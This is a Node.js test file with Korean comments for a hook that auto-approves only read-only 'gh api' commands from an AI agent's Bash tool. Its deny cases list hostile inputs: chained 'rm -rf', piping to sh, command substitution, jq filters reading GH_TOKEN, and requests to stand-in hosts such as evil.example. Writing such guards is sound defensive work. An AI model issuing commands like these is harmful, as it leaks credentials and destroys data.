#!/usr/bin/env node
// RPL-309 fixtures: gh api 읽기(GET) 자동 허용 판정과 훅 CLI 출력.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { decideGhApiRead, ghApiReadAllowOutput } from "./lib/gh-api-read-allow.mjs";

const here = path.dirname(fileURLToPath(import.meta.url));
const hookPath = path.join(here, "gh-api-read-allow-hook.mjs");

const allowCases = [
  "gh api repos/o/r/pulls/1",
  'gh api "repos/o/r/pulls/1"',
  "gh api -X GET repos/o/r/pulls/1",
  "gh api -XGET repos/o/r/pulls/1",
  "gh api --method GET repos/o/r/pulls/1",
  "gh api --method=GET repos/o/r/pulls/1",
  "gh api repos/o/r/pulls/1 --jq '.number'",
  "gh api repos/o/r/pulls/1 --jq '.[] | .name'",
  "gh api repos/o/r/pulls --paginate",
  "gh api repos/o/r/pulls -q .title -t '{{.}}'",
  "gh api 'repos/o/r/pulls?state=open' --paginate --include",
  "gh api /repos/o/r/pulls/1",
  "gh api user",
  "gh api rate_limit --jq '.resources.core'",
  // F1 경계 확인: env 단어 경계만 거부하고 환경 관련 일반 필드명은 통과.
  "gh api repos/o/r/pulls --jq '.[].name'",
  "gh api repos/o/r/pulls --jq '.environment'",
  "gh api repos/o/r/pulls -q .environment",
];

const denyCases = [
  "gh api -X PUT repos/ranikun-labs/oh-my-ai/pulls/1/merge",
  "gh api --method PATCH repos/o/r/pulls/1",
  "gh api --method=POST repos/o/r/pulls/1",
  "gh api -XPOST repos/o/r/pulls/1",
  "gh api -X get repos/o/r/pulls/1",
  "gh api -f body=x repos/o/r/issues/1/comments",
  "gh api -fbody=x repos/o/r/issues/1/comments",
  "gh api -F x=@f repos/o/r/issues/1/comments",
  "gh api --field x=y repos/o/r/pulls/1",
  "gh api --raw-field x=y repos/o/r/pulls/1",
  "gh api --input f repos/o/r/pulls/1",
  "gh api --input=f repos/o/r/pulls/1",
  "gh api -H 'X-HTTP-Method-Override: PUT' repos/o/r/pulls/1",
  "gh api a; rm -rf x",
  "gh api a && rm x",
  "gh api a || rm x",
  "gh api a | sh",
  "gh api a > out",
  "gh api a < in",
  "gh api repos/$(whoami)/pulls",
  "gh api `whoami`",
  "gh api \"repos/$HOME\"",
  "gh api repos/o/r -*",
  "gh api repos/o/r/pulls?state=open",
  "gh api repos/o/r/pulls/{1,2}",
  "gh api a\nrm x",
  "gh api a b",
  "gh api",
  "gh api graphql -f query='{viewer{login}}'",
  "gh api repos/o/r/graphql",
  "gh pr list",
  "echo gh api repos/o/r",
  "gh api 'unterminated",
  "/usr/bin/gh api repos/o/r/pulls/1",
  "GH_TOKEN=x gh api repos/o/r/pulls/1",
  "gh api repos/o/r/pulls/1 --unknown-flag",
  // RPL-309 F1: jq 필터로 환경변수(토큰) 읽기 차단.
  "gh api rate_limit --jq 'env.GH_TOKEN'",
  "gh api r --jq '$ENV'",
  "gh api r --jq 'env'",
  "gh api r --jq '$ENV.X'",
  "gh api r -q env",
  "gh api r --jq=env",
  "gh api r --jq '.a|env'",
  // RPL-309 F2: 외부 호스트 전송 차단.
  "gh api https://evil.example/x",
  "gh api 'https://api.github.com@evil.example/x'",
  "gh api --hostname evil.example r",
  "gh api https://api.github.com/repos/o/r/pulls/1",
  "gh api http://x",
  "gh api //evil/x",
  "gh api evil.example@x/y",
];

for (const cmd of allowCases) {
  assert.ok(decideGhApiRead(cmd), `allow expected: ${cmd}`);
  assert.equal(ghApiReadAllowOutput({ tool_name: "Bash", tool_input: { command: cmd } })?.hookSpecificOutput?.permissionDecision, "allow", cmd);
}
for (const cmd of denyCases) {
  assert.equal(decideGhApiRead(cmd), null, `deny expected: ${cmd}`);
  assert.equal(ghApiReadAllowOutput({ tool_name: "Bash", tool_input: { command: cmd } }), null, cmd);
}

// 훅 입력 형태 가드: Bash 아닌 도구, 입력 누락, 잘못된 타입은 모두 무결정.
assert.equal(ghApiReadAllowOutput({ tool_name: "Read", tool_input: { command: "gh api repos/o/r" } }), null);
assert.equal(ghApiReadAllowOutput({ tool_name: "Bash" }), null);
assert.equal(ghApiReadAllowOutput(null), null);
assert.equal(decideGhApiRead(undefined), null);
assert.equal(decideGhApiRead(42), null);

// CLI 경로: 허용은 JSON 한 줄, 거부·깨진 입력은 무출력이며 exit 0.
function runHook(stdin) {
  const r = spawnSync(process.execPath, [hookPath], { input: stdin, encoding: "utf8" });
  return { status: r.status, stdout: r.stdout };
}
const allowRun = runHook(JSON.stringify({ tool_name: "Bash", tool_input: { command: "gh api repos/o/r/pulls/1 --jq '.number'" } }));
assert.equal(allowRun.status, 0);
assert.equal(JSON.parse(allowRun.stdout).hookSpecificOutput.permissionDecision, "allow");

const denyRun = runHook(JSON.stringify({ tool_name: "Bash", tool_input: { command: "gh api -X PUT repos/o/r/pulls/1/merge" } }));
assert.equal(denyRun.status, 0);
assert.equal(denyRun.stdout, "");

for (const broken of ["not json", "", "{"]) {
  const r = runHook(broken);
  assert.equal(r.status, 0, `broken stdin exit: ${broken}`);
  assert.equal(r.stdout, "", `broken stdin output: ${broken}`);
}

console.log(`test-gh-api-read-allow: ok (allow ${allowCases.length}, deny ${denyCases.length}, cli 5)`);
